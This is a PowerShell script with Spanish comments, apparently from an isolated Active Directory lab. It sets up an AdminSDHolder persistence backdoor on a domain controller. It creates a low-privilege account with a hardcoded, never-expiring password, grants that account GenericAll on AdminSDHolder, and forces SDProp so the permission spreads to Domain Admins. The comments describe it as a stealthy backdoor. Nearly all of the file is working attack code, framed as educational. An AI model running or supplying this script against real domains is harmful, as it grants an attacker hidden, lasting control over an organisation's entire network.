#requires -RunAsAdministrator
# === EJECUTAR EN: DC01 (como Domain Admin) ===
# Persistencia via AdminSDHolder: el objeto CN=AdminSDHolder es la PLANTILLA de ACL que el
# proceso SDProp (cada ~60 min) ESTAMPA sobre todos los grupos/usuarios protegidos (Domain
# Admins, Enterprise Admins, etc.). Si concedemos GenericAll sobre AdminSDHolder a un usuario
# sin privilegios, tras SDProp ese usuario tendra GenericAll sobre Domain Admins -> puede
# meterse en el grupo cuando quiera. Backdoor sigiloso y persistente.
# Dominio AD de laboratorio AISLADO. Solo educativo.
param(
    [string]$User = 'lowpriv',
    [string]$Pass = 'P@ssw0rd123!'
)
$ErrorActionPreference = 'Stop'
Import-Module ActiveDirectory

if (-not (Get-ADUser -Filter "sAMAccountName -eq '$User'" -ErrorAction SilentlyContinue)) {
    New-ADUser -Name $User -SamAccountName $User -Enabled $true `
        -AccountPassword (ConvertTo-SecureString $Pass -AsPlainText -Force) -PasswordNeverExpires $true
    Write-Host "[+] Usuario $User / $Pass creado." -ForegroundColor Green
}

# 1. Conceder GenericAll a lowpriv sobre AdminSDHolder
$dn  = "CN=AdminSDHolder,CN=System,$((Get-ADDomain).DistinguishedName)"
$sid = (Get-ADUser $User).SID
$acl = Get-Acl "AD:$dn"
$acl.AddAccessRule((New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
    $sid,[System.DirectoryServices.ActiveDirectoryRights]::GenericAll,
    [System.Security.AccessControl.AccessControlType]::Allow,
    [System.DirectoryServices.ActiveDirectorySecurityInheritance]::All)))
Set-Acl "AD:$dn" $acl
Write-Host "[+] GenericAll concedido a '$User' sobre AdminSDHolder." -ForegroundColor Green

# 2. Forzar SDProp ya (en vez de esperar ~60 min)
$rootDSE = [ADSI]"LDAP://RootDSE"
$rootDSE.UsePropertyCache = $false
$rootDSE.Put("runProtectAdminGroupsTask",1)
$rootDSE.SetInfo()
Write-Host "[+] SDProp forzado (runProtectAdminGroupsTask)." -ForegroundColor Green
Write-Host "[i] Tras unos segundos, '$User' tendra GenericAll sobre 'Domain Admins'." -ForegroundColor Yellow
Write-Host "[i] Comprueba con enumerate.ps1 y luego exploit.ps1 (como $User)." -ForegroundColor Yellow
